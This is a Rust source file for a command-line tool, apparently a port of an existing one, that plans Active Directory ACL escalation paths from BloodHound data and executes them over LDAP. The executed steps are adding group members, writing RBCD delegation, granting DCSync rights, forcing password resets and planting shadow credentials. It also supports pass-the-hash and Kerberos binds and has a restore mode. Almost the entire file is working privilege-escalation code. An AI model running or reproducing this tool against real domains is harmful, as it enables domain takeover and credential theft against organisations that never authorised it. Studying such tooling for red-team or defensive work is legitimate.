// AclForge — plan and perform Active Directory ACL escalation paths.
// FOR AUTHORIZED TESTING ONLY.
//
// Usage:
//   aclforge -f bloodhound.json -s <start> -d <target> [--execute --host DC -u USER -p PASS --base-dn DN]
//   aclforge --restore state.json --host DC -u USER -p PASS
//   aclforge -f bh.json -s alice -d "Domain Admins" --dump-ldap "CN=...,DC=..." member
//
// This port: shortest-path ACL analysis from BloodHound JSON, step planning,
// real LDAP execution for AddMember / RBCD / DCSync / ACL grant, and restore.

use aclforge::bh::{self, Graph};
use aclforge::steps::{self, Action};
use anyhow::{bail, Context, Result};
use bloodyad::ber;
use bloodyad::ldap::{Entry, LdapClient};
use bloodyad::sid;
use clap::Parser;
use serde::{Deserialize, Serialize};
use std::path::PathBuf;

#[derive(Parser, Debug)]
#[command(name = "aclforge", version = "1.4.0",
          about = "AD ACL exploitation path planning (Rust port, authorized testing only)")]
struct Args {
    /// BloodHound JSON
    #[arg(short = 'f', long)]
    file: Option<PathBuf>,
    /// Starting principal (SID, name or DN)
    #[arg(short = 's', long, visible_alias = "from")]
    start: Option<String>,
    /// Target principal (SID, name or DN)
    #[arg(short = 'd', long, visible_alias = "to")]
    target: Option<String>,
    /// LDAP host
    #[arg(long)]
    host: Option<String>,
    /// LDAP port (default 389; 636 with --ssl)
    #[arg(long)]
    port: Option<u16>,
    /// Implicit TLS (LDAPS)
    #[arg(long)]
    ssl: bool,
    /// StartTLS upgrade on the plain port
    #[arg(long)]
    starttls: bool,
    /// Accept invalid TLS certificates/hostnames
    #[arg(long)]
    insecure: bool,
    /// NTLM bind with the password (NT hash derived locally)
    #[arg(long)]
    ntlm: bool,
    /// NT hash hex for pass-the-hash NTLM bind
    #[arg(long = "hash")]
    nt_hash: Option<String>,
    /// Kerberos bind (password -> TGT -> ldap ticket -> GSS-KRB5 SASL)
    #[arg(long)]
    kerberos: bool,
    /// Password to set for ForceChangePassword steps (default: generated)
    #[arg(long = "new-password")]
    new_password: Option<String>,
    /// LDAP username
    #[arg(short = 'u', long)]
    username: Option<String>,
    /// LDAP password
    #[arg(short = 'p', long)]
    password: Option<String>,
    /// Username of the path source principal when it differs from -u
    #[arg(long = "source-user")]
    source_user: Option<String>,
    /// Password of the source principal (rebind after the first step)
    #[arg(long = "source-password")]
    source_password: Option<String>,
    /// Base DN
    #[arg(long)]
    base_dn: Option<String>,
    /// Path algorithm: dijkstra (default) | shortest | allsimple
    #[arg(short = 'a', long, default_value = "dijkstra")]
    algorithm: String,
    /// Source object type filter (User/Group/Domain/Computer)
    #[arg(long = "from-type", default_value = "")]
    from_type: String,
    /// Destination object type filter (User/Group/Domain/Computer)
    #[arg(long = "to-type", default_value = "")]
    to_type: String,
    /// Show the plan only, never touch LDAP
    #[arg(long = "dry-run")]
    dry_run: bool,
    /// Execute the planned steps over LDAP
    #[arg(long)]
    execute: bool,
    /// Restore a previous execution from its state file
    #[arg(short = 'r', long)]
    restore: Option<PathBuf>,
    /// State file for --execute
    #[arg(long, default_value = "aclforge_state.json")]
    state: PathBuf,
    /// Read one LDAP attribute (DN + attribute) and print it as hex
    #[arg(long = "dump-ldap", num_args = 1..=2, value_names = ["DN", "ATTR"])]
    dump_ldap: Vec<String>,
    #[arg(short = 'v', long)]
    verbose: bool,
}

#[derive(Serialize, Deserialize, Debug, Clone)]
#[serde(tag = "kind")]
enum StateEntry {
    Member { dn: String, added: String },
    Attr { dn: String, attr: String, original_hex: String, added_hex: String },
}

fn hex(data: &[u8]) -> String {
    data.iter().map(|b| format!("{:02x}", b)).collect()
}

fn unhex(s: &str) -> Vec<u8> {
    (0..s.len() / 2)
        .filter_map(|i| u8::from_str_radix(&s[i * 2..i * 2 + 2], 16).ok())
        .collect()
}

struct Conn {
    client: LdapClient,
    me_dn: String,
    me_sid: Vec<u8>,
    tls: bool,
}

fn split_user_domain(user: &str, base_dn: &str) -> (String, String) {
    if let Some((u, d)) = user.split_once('@') {
        (u.to_string(), d.to_uppercase())
    } else if let Some((d, u)) = user.split_once('\\') {
        (u.to_string(), d.to_uppercase())
    } else {
        // derive realm from base DN (DC=TEST,DC=LOCAL -> TEST.LOCAL)
        let realm = base_dn
            .split(',')
            .filter_map(|p| p.trim().to_lowercase().strip_prefix("dc=").map(|s| s.to_string()))
            .collect::<Vec<_>>()
            .join(".")
            .to_uppercase();
        (user.to_string(), realm)
    }
}

fn connect(args: &Args) -> Result<Conn> {
    let user = args.username.clone().context("-u is required")?;
    let pass = args.password.clone().unwrap_or_default();
    connect_with(args, &user, &pass, true)
}

/// Connect and bind as `user`. `extended` enables --hash/--kerberos, which are
/// only meaningful for the initial bind.
fn connect_with(args: &Args, user: &str, pass: &str, extended: bool) -> Result<Conn> {
    let host = args.host.as_deref().context("--host is required")?;
    let base_dn = args.base_dn.clone().context("--base-dn is required")?;
    if args.ssl && args.starttls {
        bail!("--ssl and --starttls are mutually exclusive");
    }
    let port = args.port.unwrap_or(if args.ssl { 636 } else { 389 });
    let tls = args.ssl || args.starttls;
    let mut client = if args.ssl {
        LdapClient::connect_tls(host, port, args.insecure)
    } else if args.starttls {
        LdapClient::connect_starttls(host, port, args.insecure)
    } else {
        LdapClient::connect(host, port)
    }
    .with_context(|| format!("cannot connect to {}:{}", host, port))?;

    if extended && args.nt_hash.is_some() {
        let h = args.nt_hash.as_ref().expect("checked");
        let raw = bloodyad::ntlm::parse_hex(h).context("invalid --hash (hex)")?;
        if raw.len() != 16 {
            bail!("--hash must be 16 bytes (32 hex chars)");
        }
        let mut nt = [0u8; 16];
        nt.copy_from_slice(&raw);
        let (u, d) = split_user_domain(user, &base_dn);
        client.bind_ntlm(&u, &d, &nt)?;
        eprintln!("[+] NTLM bind (hash) as {}\\{}", d, u);
    } else if extended && args.kerberos {
        let (u, realm) = split_user_domain(user, &base_dn);
        if realm.is_empty() {
            bail!("--kerberos needs a UPN user (user@domain) or DOMAIN\\user");
        }
        let tgt = adpeas::krb::get_tgt(host, &u, &realm, pass)
            .with_context(|| format!("Kerberos TGT for {}\\{} from {}", realm, u, host))?;
        let spn = format!("ldap/{}", host);
        let (ticket, sess_key, sess_etype) =
            adpeas::krb::get_service_ticket(host, &tgt, &u, &realm, &spn)
                .with_context(|| format!("service ticket for {}", spn))?;
        let token = adpeas::krb::build_ap_req_token(&ticket, &sess_key, sess_etype, &u, &realm);
        client.bind_kerberos(&token)?;
        eprintln!("[+] Kerberos bind as {}\\{} (SPN {})", realm, u, spn);
    } else if extended && args.ntlm {
        let (u, d) = split_user_domain(user, &base_dn);
        let nt = bloodyad::ntlm::nt_hash(pass);
        client.bind_ntlm(&u, &d, &nt)?;
        eprintln!("[+] NTLM bind as {}\\{}", d, u);
    } else {
        client.bind_simple(user, pass)?;
        eprintln!("[+] bound as {} -> {}:{}", user, host, port);
    }

    // find ourselves (DN + SID)
    let sam = user.split('@').next().unwrap_or(user).trim_end_matches('$');
    let entries = client.search(
        &base_dn,
        ber::filter_eq("sAMAccountName", sam),
        &["distinguishedName", "objectSid"],
    )?;
    let (me_dn, me_sid) = match entries.first() {
        Some(me) => {
            let sid = me.first_bytes("objectSid").cloned().unwrap_or_default();
            (me.dn.clone(), sid)
        }
        None => {
            // Non-AD directories (public LDAP, OpenLDAP) have no sAMAccountName
            // or objectSid. Binding works; only AD-specific operations need them.
            eprintln!(
                "[!] bound user not found under {} (non-AD directory?); self SID unavailable",
                base_dn
            );
            (String::new(), Vec::new())
        }
    };
    eprintln!("[+] self: {} ({})", me_dn, sid::sid_to_string(&me_sid));
    Ok(Conn { client, me_dn, me_sid, tls })
}

/// sAMAccountName from a BloodHound display name (ALICE@TEST.LOCAL) or DN.
fn sam_of_name(name: &str) -> String {
    let base = name.split('@').next().unwrap_or(name).trim();
    if base.len() > 3 && base[..3].eq_ignore_ascii_case("cn=") {
        return base[3..].split(',').next().unwrap_or(&base[3..]).to_string();
    }
    base.to_string()
}

/// Credentials for the post-step rebind, following the original precedence:
/// an explicit source principal wins, then --source-password, then a plain
/// refresh of the current bind.
fn rebind_credentials(args: &Args, source_sam: &str, current_user: &str) -> (String, String) {
    match (&args.source_password, &args.source_user) {
        (Some(pw), Some(u)) => (u.clone(), pw.clone()),
        (Some(pw), None) => (source_sam.to_string(), pw.clone()),
        (None, Some(u)) => (u.clone(), args.password.clone().unwrap_or_default()),
        (None, None) => (current_user.to_string(), args.password.clone().unwrap_or_default()),
    }
}

fn get_attr(conn: &mut Conn, dn: &str, attr: &str) -> Result<Option<Vec<u8>>> {
    let entries: Vec<Entry> = conn.client.search_scoped(dn, 0, ber::filter_present("objectClass"), &[attr])?;
    match entries.first() {
        Some(e) => Ok(e.first_bytes(attr).cloned()),
        None => bail!("object not found: {}", dn),
    }
}

fn save_state(path: &PathBuf, entries: &[StateEntry]) -> Result<()> {
    std::fs::write(path, serde_json::to_string_pretty(entries)?)?;
    Ok(())
}

fn perform(
    conn: &mut Conn,
    step: &steps::Step,
    state: &mut Vec<StateEntry>,
    state_path: &PathBuf,
    new_password: &Option<String>,
) -> Result<()> {
    match &step.action {
        Action::AddMember => {
            println!("[*] AddMember {} -> {}", conn.me_dn, step.to_dn);
            let rc = conn.client.modify(&step.to_dn, 0, "member", &[conn.me_dn.clone().into_bytes()])?;
            if rc != 0 {
                bail!("LDAP modify failed with result {}", rc);
            }
            state.push(StateEntry::Member { dn: step.to_dn.clone(), added: conn.me_dn.clone() });
        }
        Action::Rbcd => {
            println!("[*] RBCD {} -> {}", conn.me_dn, step.to_dn);
            let original = get_attr(conn, &step.to_dn, "msDS-AllowedToActOnBehalfOfOtherIdentity")?.unwrap_or_default();
            let sd = steps::rbcd_sd(&conn.me_sid);
            let rc = conn.client.modify(&step.to_dn, 2, "msDS-AllowedToActOnBehalfOfOtherIdentity", &[sd.clone()])?;
            if rc != 0 {
                bail!("LDAP modify failed with result {}", rc);
            }
            state.push(StateEntry::Attr {
                dn: step.to_dn.clone(),
                attr: "msDS-AllowedToActOnBehalfOfOtherIdentity".into(),
                original_hex: hex(&original),
                added_hex: hex(&sd),
            });
        }
        Action::Dcsync | Action::GrantAcl => {
            let attr = "nTSecurityDescriptor";
            println!("[*] {} {} -> {}", if step.action == Action::Dcsync { "DCSync" } else { "GrantAcl" }, step.from_dn, step.to_dn);
            let original = get_attr(conn, &step.to_dn, attr)?.context("target has no nTSecurityDescriptor")?;
            let aces = if step.action == Action::Dcsync {
                steps::dcsync_aces(&conn.me_sid)
            } else {
                vec![steps::allow_ace(&conn.me_sid, 0x000F_01FF)]
            };
            let new_sd = steps::add_aces(&original, &aces)?;
            let rc = conn.client.modify(&step.to_dn, 2, attr, &[new_sd.clone()])?;
            if rc != 0 {
                bail!("LDAP modify failed with result {}", rc);
            }
            state.push(StateEntry::Attr {
                dn: step.to_dn.clone(),
                attr: attr.into(),
                original_hex: hex(&original),
                added_hex: hex(&new_sd),
            });
        }
        Action::ForceChangePassword => {
            if !conn.tls {
                bail!("ForceChangePassword requires LDAPS/StartTLS (--ssl/--starttls): \
                       unicodePwd writes are rejected over plain LDAP");
            }
            let password = new_password
                .clone()
                .unwrap_or_else(steps::generate_password);
            println!("[*] ForceChangePassword {} (new password: {})", step.to_dn, password);
            let value = steps::unicode_pwd_value(&password);
            let rc = conn.client.modify(&step.to_dn, 2, "unicodePwd", &[value])?;
            if rc != 0 {
                bail!("unicodePwd modify failed with result {}", rc);
            }
            // unicodePwd is write-only: the original cannot be restored.
            state.push(StateEntry::Attr {
                dn: step.to_dn.clone(),
                attr: "unicodePwd".into(),
                original_hex: String::new(),
                added_hex: String::new(),
            });
        }
        Action::ShadowCredentials => {
            println!("[*] ShadowCredentials {} -> {}", conn.me_dn, step.to_dn);
            let (key, key_pem) = adpeas::pkinit::rsa_generate_keypair_pem(2048)
                .ok_or_else(|| anyhow::anyhow!("RSA key generation failed (OS entropy unavailable)"))?;
            let n_bytes = key.n.to_bytes_be();
            let e_bytes = key.e.to_bytes_be();
            let spki = steps::spki_rsa(&n_bytes, &e_bytes);
            let link = steps::key_credential_link(&spki, &steps::random_guid(), &steps::random_guid());
            let rc = conn
                .client
                .modify(&step.to_dn, 0, "msDS-KeyCredentialLink", &[link.clone()])?;
            if rc != 0 {
                bail!("msDS-KeyCredentialLink modify failed with result {}", rc);
            }
            let sanitized: String = step
                .to_dn
                .chars()
                .map(|c| if c.is_alphanumeric() { c } else { '_' })
                .collect();
            let key_path = state_path.with_file_name(format!("shadow_{}.pem", sanitized));
            std::fs::write(&key_path, &key_pem)
                .with_context(|| format!("cannot write shadow key {}", key_path.display()))?;
            println!("[+] shadow-credential private key saved to {}", key_path.display());
            state.push(StateEntry::Attr {
                dn: step.to_dn.clone(),
                attr: "msDS-KeyCredentialLink".into(),
                original_hex: String::new(),
                added_hex: hex(&link),
            });
        }
        Action::Manual(m) => {
            println!("[!] manual step: {} ({})", m, step.right);
        }
    }
    Ok(())
}

fn restore(conn: &mut Conn, entries: &[StateEntry]) -> Result<()> {
    for e in entries.iter().rev() {
        match e {
            StateEntry::Member { dn, added } => {
                println!("[*] restore member: remove {} from {}", added, dn);
                let rc = conn.client.modify(dn, 1, "member", &[added.clone().into_bytes()])?;
                if rc != 0 {
                    println!("[!] restore member failed with result {}", rc);
                }
            }
            StateEntry::Attr { dn, attr, original_hex, added_hex } => {
                if attr == "unicodePwd" {
                    // Write-only attribute: the previous password cannot be restored.
                    println!("[!] cannot restore unicodePwd on {} (write-only attribute)", dn);
                    continue;
                }
                if original_hex.is_empty() {
                    println!("[*] restore {} on {}: delete", attr, dn);
                    let rc = conn.client.modify(dn, 1, attr, &[unhex(added_hex)])?;
                    if rc != 0 {
                        println!("[!] restore delete failed with result {}", rc);
                    }
                } else {
                    println!("[*] restore {} on {}: original value", attr, dn);
                    let rc = conn.client.modify(dn, 2, attr, &[unhex(original_hex)])?;
                    if rc != 0 {
                        println!("[!] restore replace failed with result {}", rc);
                    }
                }
            }
        }
    }
    Ok(())
}

fn main() -> Result<()> {
    let args = Args::parse();

    // ---- restore mode ----
    if let Some(path) = &args.restore {
        let entries: Vec<StateEntry> = serde_json::from_str(&std::fs::read_to_string(path)?)?;
        let mut conn = connect(&args)?;
        restore(&mut conn, &entries)?;
        println!("[+] {} action(s) restored", entries.len());
        return Ok(());
    }

    // ---- dump mode ----
    if !args.dump_ldap.is_empty() {
        if args.dump_ldap.len() != 2 {
            bail!("--dump-ldap needs <DN> <ATTR>");
        }
        let mut conn = connect(&args)?;
        let dn = &args.dump_ldap[0];
        let attr = args.dump_ldap[1].to_lowercase();
        let entries = conn.client.search_scoped(dn, 0, ber::filter_present("objectClass"), &[attr.as_str()])?;
        let mut values: Vec<String> = Vec::new();
        for e in &entries {
            if let Some(vals) = e.attrs.get(&attr) {
                for v in vals {
                    values.push(hex(v));
                }
            }
        }
        println!("{}", if values.is_empty() { "<none>".to_string() } else { values.join(";") });
        return Ok(());
    }

    // ---- analysis / execute mode ----
    let file = args.file.as_ref().context("-f <bloodhound.json> is required")?;
    let start_arg = args.start.as_ref().context("-s <start> is required")?;
    let target_arg = args.target.as_ref().context("-d <target> is required")?;

    let g = Graph::from_json(&std::fs::read_to_string(file)?)?;
    let start = g
        .resolve_typed(start_arg, &args.from_type)
        .with_context(|| format!("unknown start principal '{}'", start_arg))?;
    let target = g
        .resolve_typed(target_arg, &args.to_type)
        .with_context(|| format!("unknown target principal '{}'", target_arg))?;

    let algorithm = args.algorithm.to_lowercase();
    let mut alternatives: Vec<Vec<bh::Edge>> = Vec::new();
    let path = match algorithm.as_str() {
        "shortest" | "shortestonly" | "bfs" => g.find_path(&start, &target),
        "allsimple" => {
            let all = g.find_all_simple_paths(&start, &target, 8);
            let mut it = all.into_iter();
            let first = it.next();
            alternatives = it.collect();
            first
        }
        _ => g.find_path_weighted(&start, &target),
    }
    .with_context(|| format!("no ACL path from {} to {}", start_arg, target_arg))?;

    let cost: u64 = path.iter().map(|e| g.edge_cost(e)).sum();
    println!(
        "[+] path ({}): {} -> {} ({} edge(s), cost {})",
        algorithm, start_arg, target_arg, path.len(), cost
    );
    for (i, e) in path.iter().enumerate() {
        let from = g.node(&e.from).map(|n| n.name.clone()).unwrap_or(e.from.clone());
        let to = g.node(&e.to).map(|n| n.name.clone()).unwrap_or(e.to.clone());
        println!("    {}. {} --{}--> {}", i + 1, from, e.right, to);
    }
    for (n, alt) in alternatives.iter().enumerate() {
        let alt_cost: u64 = alt.iter().map(|e| g.edge_cost(e)).sum();
        println!("[~] alternate path {} ({} edge(s), cost {})", n + 2, alt.len(), alt_cost);
    }

    let plan = steps::plan(&g, &path);
    println!("\n[+] plan:");
    for (i, s) in plan.iter().enumerate() {
        println!("    {}. {}", i + 1, s.describe());
    }

    if args.execute && !args.dry_run {
        let mut conn = connect(&args)?;
        if conn.me_sid.is_empty() {
            bail!("cannot resolve the bound user's SID; execution requires an Active Directory target");
        }
        let mut current_user = args.username.clone().unwrap_or_default();
        let source_sam = args.source_user.clone().unwrap_or_else(|| {
            g.node(&start)
                .map(|n| sam_of_name(&n.name))
                .unwrap_or_else(|| current_user.clone())
        });
        let mut state: Vec<StateEntry> = Vec::new();
        for (i, s) in plan.iter().enumerate() {
            perform(&mut conn, s, &mut state, &args.state, &args.new_password)?;
            save_state(&args.state, &state)?;

            // Refresh the bind so the rights just granted take effect. The
            // the original tool rebinds after every step for the same reason.
            if i + 1 < plan.len() {
                let (user, pass) = rebind_credentials(&args, &source_sam, &current_user);
                let extended = user.eq_ignore_ascii_case(&current_user);
                match connect_with(&args, &user, &pass, extended) {
                    Ok(c) => {
                        conn = c;
                        current_user = user.clone();
                        eprintln!("[+] rebound as {} (rights refreshed)", user);
                    }
                    Err(e) => eprintln!(
                        "[!] rebind as {} failed: {:#}; continuing with the current session",
                        user, e
                    ),
                }
            }
        }
        println!("[+] executed {} action(s); state saved to {}", state.len(), args.state.display());
        println!("[*] undo with: aclforge --restore {}", args.state.display());
    } else {
        println!("\n[*] dry-run: pass --execute (with --host/-u/-p/--base-dn) to perform the steps");
    }
    Ok(())
}
